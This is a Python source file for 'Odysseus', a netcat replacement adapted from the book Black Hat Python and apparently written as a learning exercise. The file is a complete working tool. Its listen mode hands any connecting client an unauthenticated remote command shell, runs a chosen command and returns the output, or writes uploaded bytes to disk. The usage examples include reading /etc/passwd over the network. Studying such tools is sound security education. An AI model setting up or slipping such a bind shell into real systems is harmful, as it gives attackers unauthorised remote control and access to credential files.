#Odysseus: A Python Netcat Replacement from Black Hat Python by Justin Seitz

#Import Statements
import argparse
import socket as sock
import subprocess
import sys
import shlex
import threading
import textwrap


#Execute Function
def execute(command):
    command = command.strip()
    if not command:
        return
    #Run the command and get the output
    output = subprocess.check_output(shlex.split(command), stderr=subprocess.STDOUT)
    return output.decode()


#Odysseus Class
class Odysseus:
    
    #Constructor 
    def __init__(self, args, buffer=None):
        self.args = args
        self.buffer = buffer
        self.socket = sock.socket(sock.AF_INET, sock.SOCK_STREAM)
        self.socket.setsockopt(sock.SOL_SOCKET, sock.SO_REUSEADDR, 1)
        
    #Run Method
    def run(self):
        #Check if listening or sending
        if self.args.listen:
            self.listen()
        else:
            self.send()
        
    #Send Method
    def send(self):
        #Connect to target host
        self.socket.connect((self.args.target, self.args.port))
        
        #Send data from buffer if any
        if self.buffer:
            self.socket.send(self.buffer)
        
        #Attempt to receive data from the target    
        try:
            while True:
                receive_length = 1
                response = ''
                
                #Receive data in 4096 bytechunks
                while receive_length:
                    
                    data = self.socket.recv(4096)
                    receive_length = len(data)
                    response += data.decode()
                    
                    #Break if less than 4096 received
                    if receive_length < 4096:
                        break
                
                if response:
                    print(response)
                    buffer = input('> ')
                    buffer += '\n'
                    self.socket.send(buffer.encode())
        
        #Exit on user termination Ctrl+C
        except KeyboardInterrupt:
            print('User terminated. Closing connection.')
            self.socket.close()
            sys.exit()
            #End send Method    
    
    #Listen Method
    def listen(self):
        #Bind to target IP and port; Max 5 connections
        try:
            self.socket.bind((self.args.target, self.args.port))
            self.socket.listen(5)
            print(f'Listening on {self.args.target}:{self.args.port}')
        
        #Error handling for binding issues
        except OSError as e:
            print(f'Error: Cannot bind to {self.args.target}:{self.args.port}')
            print(f'Reason: {e}')
            sys.exit(1)
        
        while True:
            client_socket, _ = self.socket.accept()
            client_thread = threading.Thread(target=self.handle, args=(client_socket,))
            client_thread.start()
            #End listen Method
            
    #Handle Method
    def handle(self, client_socket):
        #If execute argument specified
        if self.args.execute:
            output = execute(self.args.execute)
            client_socket.send(output.encode())
        
        #If upload argument specified    
        elif self.args.upload:
            file_buffer = b''
            
            #Receive data until none left
            while True:
                data = client_socket.recv(4096)
                if data:
                    file_buffer += data
                else:
                    break
            
            #Write to file
            with open(self.args.upload, 'wb') as file:
                file.write(file_buffer)
                
            message = f'Saved file {self.args.upload}\n'
            client_socket.send(message.encode())
        
        #If command shell argument specified
        elif self.args.command:
            command_buffer = b''
            
            #Attempt to receive commands from client
            while True:
                try:
                    client_socket.send(b'<Odysseus:#> ')
                    
                    #Receive until newline
                    while '\n' not in command_buffer.decode():
                        command_buffer += client_socket.recv(64)
                    
                    #Execute command
                    response = execute(command_buffer.decode())
                    
                    #Send back response
                    if response:
                        client_socket.send(response.encode())
                        command_buffer = b''
                        
                #Exit of server kills connection
                except Exception as e:
                    print(f'Server killed {e}')
                    self.socket.close()
                    sys.exit()
                    #End handle Method    




#Main Function
if __name__ == '__main__':
    #Create argument parser from argparse library
    parser = argparse.ArgumentParser(
        description='Odysseus Network Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent('''Example Usage:
            Odysseus.py -t 192.168.1.108 -p 5555 -l -c # Command shell
            Odysseus.py -t 192.168.1.108 -p 5555 -l -u =file.txt # Upload to file
            Odysseus.py -t 192.168.1.108 -p 5555 -l -e=\"cat /etc/passwd\" # Execute command
            echo 'ABCDEFGHI' | ./Odysseus.py -t 192.168.1.108 -p 135 # Echo text to server port 135
        '''))
    
    #Add arguments
    parser.add_argument('-c', '--command', action='store_true', help='Initialize a command shell')
    parser.add_argument('-e', '--execute', help='Execute specified command')
    parser.add_argument('-l', '--listen', action='store_true', help='Listen for incoming connections')
    parser.add_argument('-p', '--port', type=int, default=5555, help='Specify port to listen on or connect to')
    parser.add_argument('-t', '--target', default='192.168.1.203', help='Specify target IP address')
    parser.add_argument('-u', '--upload', help='Specify file to upload')
    
    #Parse the arguments
    args = parser.parse_args()
    
    #Check if listening or sending data
    if args.listen:
        buffer = ''
    else: 
        buffer = sys.stdin.read()
    #Create Odysseus object and run
    odysseus = Odysseus(args, buffer.encode())
    odysseus.run()
